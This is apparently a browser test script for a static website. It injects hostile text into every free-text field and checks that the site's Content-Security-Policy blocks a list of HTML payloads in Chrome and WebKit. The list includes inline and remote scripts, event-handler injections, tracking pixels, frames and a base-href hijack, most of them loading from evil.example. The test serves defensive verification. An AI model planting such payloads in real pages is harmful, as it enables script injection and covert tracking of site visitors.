// Hostile text in Chrome and WebKit. First a site whose release notes and data are full of it, then pages into which somebody managed to put real code.
//   WEB_TOOLS=<folder with playwright> node test/intrusion.mjs
import { createRequire } from 'node:module';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { readSite } from '../tools/lib/address.mjs';
import { collect } from '../tools/lib/releases.mjs';
import { buildSite } from '../tools/lib/site.mjs';
import { serve } from '../tools/preview.mjs';
import { inputs, root } from '../tools/stage.mjs';
import { ADDRESSES, WORDS, poison } from './hostile.mjs';
import { engines } from './engines.mjs';

const playwright = createRequire(process.env.WEB_TOOLS ? path.join(process.env.WEB_TOOLS, 'x.js') : import.meta.url)('playwright');
const site = readSite(), given = inputs({ media: path.join(root, 'test/media') }); let passed = 0, failed = 0;
const is = (ok, what, more = '') => { if (ok) passed++; else { failed++; console.log(`  FAIL ${what} ${more}`); } };
const build = async (all) => buildSite({ ...all, releases: await collect({ snapshot: all.snapshot, approved: all.approved }) });

// Every field that takes free text gets hostile text, all at the same time.
const evil = { ...given }; let fields = 0;
for (const name of ['snapshot', 'claims', 'models', 'example', 'experiments', 'development', 'project']) for (const [where] of poison(given[name], '')) {
  const at = where.slice(1).split('.'), copy = structuredClone(evil[name]); let x = copy; for (const k of at.slice(0, -1)) x = x?.[k]; if (!x) continue;
  x[at.at(-1)] = WORDS[fields % WORDS.length]; try { await build({ ...evil, [name]: copy }); evil[name] = copy; fields++; } catch { /* this field takes no free text */ }
}
evil.snapshot = structuredClone(given.snapshot); for (const r of evil.snapshot.releases) { r.name = WORDS[2]; r.notes = { changes: [...WORDS, ...ADDRESSES.map((a) => `- [evil](${a})`)].join('\n\n'), limits: WORDS.join('\n\n') }; }
const hostile = await build(evil), real = await build(given), out = Object.keys(hostile).filter((f) => f.endsWith('.html'));
is(fields > 200 && out.filter((f) => hostile[f].includes('evil')).length > 10, 'hostile text reaches the pages', `${fields} fields`);

// What a page should survive even if the build and its inspection had both failed. Each one tries to run code or to reach evil.example.
const CODE = {
  'script in the page': '<script>window.hit=1</script>', 'script from elsewhere': '<script src="https://evil.example/a.js"></script>', 'module from elsewhere': '<script type="module">import "https://evil.example/a.mjs"; window.hit=1</script>', 'handler': '<img src="x" onerror="window.hit=1">', 'svg handler': '<svg onload="window.hit=1"></svg>',
  'counting picture': '<img src="https://evil.example/t.gif" width="1" height="1" alt="">', 'picture set': '<img srcset="https://evil.example/t.gif 1x" alt="">', 'style in the page': '<style>h1{color:rgb(1,2,3)!important}</style>', 'style from elsewhere': '<link rel="stylesheet" href="https://evil.example/a.css">', 'style attribute': '<p id="evil-style" style="color:rgb(1,2,3)">x</p>', 'font': '<style>@font-face{font-family:e;src:url(https://evil.example/f.woff2)}body{font-family:e}</style>',
  'frame': '<iframe src="https://evil.example/"></iframe>', 'frame with code': '<iframe srcdoc="<script>parent.hit=1</script>"></iframe>', 'object': '<object data="https://evil.example/o"></object><embed src="https://evil.example/e">', 'film': '<video src="https://evil.example/v.mp4" autoplay muted></video>', 'sound': '<audio src="https://evil.example/a.mp3" autoplay></audio>', 'other base': '<base href="https://evil.example/"><img src="late.gif" alt="">',
};
const server = async (files) => { const folder = mkdtempSync(path.join(tmpdir(), 'site-')); for (const [f, text] of Object.entries(files)) { const to = path.join(folder, site.base, f); mkdirSync(path.dirname(to), { recursive: true }); writeFileSync(to, text); } const s = await serve(folder); return { base: `http://127.0.0.1:${s.address().port}${site.base}`, stop() { s.close(); s.closeAllConnections(); rmSync(folder, { recursive: true }); } }; };
const one = await server(hostile), broken = Object.fromEntries(Object.entries(CODE).map(([k, code], i) => [`${i}`, code]));
const two = await server({ ...real, ...Object.fromEntries(['index.html', 'help/index.html', 'privacy/index.html'].flatMap((f) => Object.entries(broken).map(([i, code]) => [`x${i}/${f}`, real[f].replace('</main>', () => `${code}</main>`)]))),
  // The same without the rules of the page: there every one of them has to work, or this test would prove nothing.
  ...Object.fromEntries(Object.entries(broken).map(([i, code]) => [`y${i}/index.html`, real['privacy/index.html'].replace(/<meta http-equiv="Content-Security-Policy"[^>]*>\n/, '').replace('</main>', () => `${code}</main>`)])) });

for (const [engine, type, launch] of engines(playwright)) {
  const browser = await type.launch(launch);
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 } }), left = []; let dialogs = 0;
  // Only what really leaves the page arrives here. What its own rules forbid is stopped before. WebKit draws the buttons of its player from pictures it makes in the page (blob:).
  await context.route((u) => u.hostname !== '127.0.0.1' && !u.href.startsWith('blob:http://127.0.0.1:'), (r) => { left.push(r.request().url()); return r.abort(); });
  const visit = async (url) => { const page = await context.newPage(); page.on('dialog', (d) => { dialogs++; d.dismiss(); }); left.length = 0; await page.goto(url); await page.waitForTimeout(150); return page; };
  for (const f of out) {
    const page = await visit(one.base + (f === '404.html' ? 'nothing' : f.replace('index.html', ''))), seen = await page.evaluate((hosts) => ({ hit: window.hit, odd: [...document.querySelectorAll('*')].filter((e) => [...e.attributes].some((a) => /^on|^style$/.test(a.name)) || /^(?:iframe|object|embed|base|form|style)$/i.test(e.tagName) || (e.tagName === 'SCRIPT' && !e.src.startsWith(`${window.origin}/`))).length, links: [...document.links].map((a) => a.href).filter((h) => { const u = new URL(h); return u.origin !== window.origin && !(u.protocol === 'https:' && hosts.includes(u.hostname)); }) }), given.site.linkHosts);
    // Every fold is opened and every field used, so that nothing waits for a click.
    await page.evaluate(() => { for (const d of document.querySelectorAll('details')) d.open = true; for (const e of document.querySelectorAll('main *')) e.dispatchEvent(new MouseEvent('mouseover', { bubbles: true })); }); for (const i of await page.locator('main input[type=search]').all()) if (await i.isVisible()) { await i.fill('evil'); await page.waitForTimeout(60); }
    is(!seen.hit && !await page.evaluate(() => window.hit) && !seen.odd && !seen.links.length && !left.length, `${engine}: ${f} with hostile data`, JSON.stringify([seen, left])); await page.close();
  }
  for (const [i, what] of Object.keys(CODE).entries()) for (const f of ['', 'help/', 'privacy/']) {
    const page = await visit(`${two.base}x${i}/${f}`), seen = await page.evaluate(() => ({ hit: window.hit, color: getComputedStyle(document.querySelector('h1')).color, own: document.querySelector('#evil-style') && getComputedStyle(document.querySelector('#evil-style')).color, base: document.baseURI.includes('evil') }));
    is(!seen.hit && !left.length && seen.color !== 'rgb(1, 2, 3)' && seen.own !== 'rgb(1, 2, 3)' && !seen.base, `${engine}: ${what} in /${f}`, JSON.stringify([seen, left])); await page.close();
  }
  for (const [i, what] of Object.keys(CODE).entries()) { const page = await visit(`${two.base}y${i}/`), worked = await page.evaluate(() => window.hit === 1 || getComputedStyle(document.querySelector('h1')).color === 'rgb(1, 2, 3)' || (document.querySelector('#evil-style') && getComputedStyle(document.querySelector('#evil-style')).color === 'rgb(1, 2, 3)')); is(worked || left.length, `${engine}: without the rules of the page, ${what} would work`); await page.close(); }
  is(!dialogs, `${engine}: no dialog`); await browser.close();
}
one.stop(); two.stop(); console.log(failed ? `${failed} failed, ${passed} passed` : `all ${passed} checks passed`); process.exit(failed ? 1 : 0);
